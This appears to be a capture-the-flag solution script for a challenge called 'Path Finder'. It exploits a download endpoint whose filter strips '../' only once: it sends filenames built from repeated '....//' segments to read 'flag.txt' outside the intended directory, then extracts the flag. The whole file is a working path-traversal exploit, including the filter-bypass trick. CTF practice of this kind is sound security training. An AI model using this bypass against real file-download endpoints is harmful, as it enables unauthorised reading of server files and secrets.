#!/usr/bin/env python3
"""Path Finder: the filter removes "../" once, so "....//" collapses into "../" after filtering."""
import re
import sys
import urllib.parse
import urllib.request

base = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:31002").rstrip("/")
for depth in range(1, 6):
    name = "....//" * depth + "flag.txt"
    try:
        body = urllib.request.urlopen(f"{base}/download?file={urllib.parse.quote(name)}", timeout=10).read().decode()
    except urllib.error.HTTPError:
        continue
    m = re.search(r"centrum\{[^}]+\}", body)
    if m:
        print(f"file={name}", file=sys.stderr)
        print(m.group(0))
        sys.exit(0)
sys.exit("flag not found")
